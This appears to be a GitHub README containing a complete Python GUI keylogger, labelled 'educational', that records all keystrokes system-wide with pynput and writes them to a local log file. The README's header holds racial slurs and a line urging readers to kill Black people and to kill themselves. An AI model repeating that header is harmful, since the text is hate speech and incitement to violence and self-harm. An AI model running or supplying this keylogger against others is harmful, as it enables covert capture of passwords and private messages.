# niger
this project help nigers
kill niggers and yourself
my name is niger
<img width="600" height="572" alt="image" src="https://github.com/user-attachments/assets/704df4ef-f82d-4277-9d05-b9abd8f9f9a5" />
** i am niga **

``` python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GUI Keylogger (educational)

Зміни від оригіналу:
- Додано графічний інтерфейс з мовними налаштуваннями
- Лог записується без timestamp'ів і без примусових переносів рядка кожну секунду
- ESC більше не зупиняє програму — зупинка тільки через кнопку "Stop"

Використовуйте тільки на власних пристроях і дотримуйтесь законів.
"""

import os
import sys
import threading
import time
import ctypes
from pynput.keyboard import Key, Listener
import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext


def get_windows_layout_lang():
    """Повертає рядковий код мови для поточної розкладки в Windows (наприклад 'en', 'uk', 'ru')."""
    try:
        hkl = ctypes.windll.user32.GetKeyboardLayout(0)
        lid = hkl & 0xffff
        mapping = {
            0x0409: 'en',  # English (United States)
            0x0422: 'uk',  # Ukrainian
            0x0419: 'ru',  # Russian
            0x0809: 'en',
        }
        return mapping.get(lid, 'unknown')
    except Exception:
        return 'unknown'


class KeyLogger:
    def __init__(self, log_file='keylog.txt'):
        self.log_file = log_file
        self.buffer = []
        self.lock = threading.Lock()
        self.listener = None
        self.running = False
        self.flush_thread = None

    def _on_press(self, key):
        try:
            ch = key.char
            with self.lock:
                self.buffer.append(ch)
        except AttributeError:
            # Обробка спеціальних клавіш (без автоматичної зупинки на ESC)
            special = {
                Key.space: ' ',
                Key.enter: '\n',
                Key.backspace: '[BACKSPACE]',
                Key.tab: '[TAB]',
            }
            txt = special.get(key, f'[{str(key)}]')
            with self.lock:
                self.buffer.append(txt)

    def start(self):
        if self.running:
            return
        self.running = True
        self.listener = Listener(on_press=self._on_press)
        self.listener.start()
        # Потік, що періодично зливає буфер у файл (без додаткових таймстампів/нових рядків)
        self.flush_thread = threading.Thread(target=self._periodic_flush, daemon=True)
        self.flush_thread.start()

    def stop(self):
        if not self.running:
            return
        self.running = False
        if self.listener:
            self.listener.stop()
            self.listener = None
        # Злити залишок буфера
        self._flush_buffer()

    def _periodic_flush(self):
        while self.running:
            time.sleep(2)
            self._flush_buffer()

    def _flush_buffer(self):
        with self.lock:
            if not self.buffer:
                return
            data = ''.join(self.buffer)
            self.buffer.clear()
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(data)
        except Exception:
            pass


class App:
    def __init__(self, root):
        self.root = root
        root.title('Keylogger GUI')
        root.geometry('700x480')

        self.logger = KeyLogger()

        self.languages = ['Auto', 'Ukrainian', 'English', 'Russian']
        self.translations = {
            'Auto': {'start': 'Start', 'stop': 'Stop', 'show': 'Show Log', 'clear': 'Clear Log'},
            'Ukrainian': {'start': 'Запустити', 'stop': 'Зупинити', 'show': 'Показати лог', 'clear': 'Очистити лог'},
            'English': {'start': 'Start', 'stop': 'Stop', 'show': 'Show Log', 'clear': 'Clear Log'},
            'Russian': {'start': 'Запустить', 'stop': 'Остановить', 'show': 'Показать лог', 'clear': 'Очистить лог'},
        }

        topframe = ttk.Frame(root)
        topframe.pack(fill='x', padx=8, pady=8)

        ttk.Label(topframe, text='Language:').pack(side='left')
        self.lang_var = tk.StringVar(value='Auto')
        self.lang_combo = ttk.Combobox(topframe, values=self.languages, state='readonly', width=12, textvariable=self.lang_var)
        self.lang_combo.pack(side='left', padx=6)
        self.lang_combo.bind('<<ComboboxSelected>>', lambda e: self._update_labels())

        self.start_btn = ttk.Button(topframe, text='Start', command=self.start_logging)
        self.start_btn.pack(side='left', padx=6)
        self.stop_btn = ttk.Button(topframe, text='Stop', command=self.stop_logging)
        self.stop_btn.pack(side='left', padx=6)

        self.show_btn = ttk.Button(topframe, text='Show Log', command=self.show_log)
        self.show_btn.pack(side='left', padx=6)

        self.clear_btn = ttk.Button(topframe, text='Clear Log', command=self.clear_log)
        self.clear_btn.pack(side='left', padx=6)

        self.status = ttk.Label(topframe, text='Layout: unknown')
        self.status.pack(side='right')

        # Live view
        self.text = scrolledtext.ScrolledText(root, wrap='word', state='disabled')
        self.text.pack(fill='both', expand=True, padx=8, pady=(0,8))

        # Update UI labels
        self._update_labels()

        # UI update loop to show recent buffer and layout
        self._ui_update()

    def _update_labels(self):
        lang = self.lang_var.get()
        trans = self.translations.get(lang, self.translations['Auto'])
        self.start_btn.config(text=trans['start'])
        self.stop_btn.config(text=trans['stop'])
        self.show_btn.config(text=trans['show'])
        self.clear_btn.config(text=trans['clear'])

    def start_logging(self):
        if not self.logger.running:
            self.logger.start()
            messagebox.showinfo('Info', 'Keylogger started')

    def stop_logging(self):
        if self.logger.running:
            self.logger.stop()
            messagebox.showinfo('Info', 'Keylogger stopped and buffer flushed')

    def show_log(self):
        log_file = self.logger.log_file
        if os.path.exists(log_file):
            with open(log_file, 'r', encoding='utf-8') as f:
                data = f.read()
            # Показати в окремому вікні
            win = tk.Toplevel(self.root)
            win.title('Log content')
            st = scrolledtext.ScrolledText(win, wrap='word')
            st.pack(fill='both', expand=True)
            st.insert('1.0', data)
            st.config(state='disabled')
        else:
            messagebox.showinfo('Info', 'Log file not found')

    def clear_log(self):
        if messagebox.askyesno('Confirm', 'Clear log file?'):
            try:
                with open(self.logger.log_file, 'w', encoding='utf-8') as f:
                    f.write('')
                messagebox.showinfo('Info', 'Log cleared')
            except Exception as e:
                messagebox.showerror('Error', f'Could not clear log: {e}')

    def _ui_update(self):
        # Show buffered text live
        if self.logger.buffer:
            with self.logger.lock:
                data = ''.join(self.logger.buffer)
                # Do not remove from buffer here; just show preview
            self.text.config(state='normal')
            self.text.insert('end', data)
            self.text.see('end')
            self.text.config(state='disabled')

        # Update layout label
        sel = self.lang_var.get()
        if sel == 'Auto':
            layout = get_windows_layout_lang()
            display = f'Layout: {layout}'
        else:
            display = f'Layout: {sel}'
        self.status.config(text=display)

        self.root.after(500, self._ui_update)


def main():
    root = tk.Tk()
    app = App(root)
    root.mainloop()


if __name__ == '__main__':
    main()

```
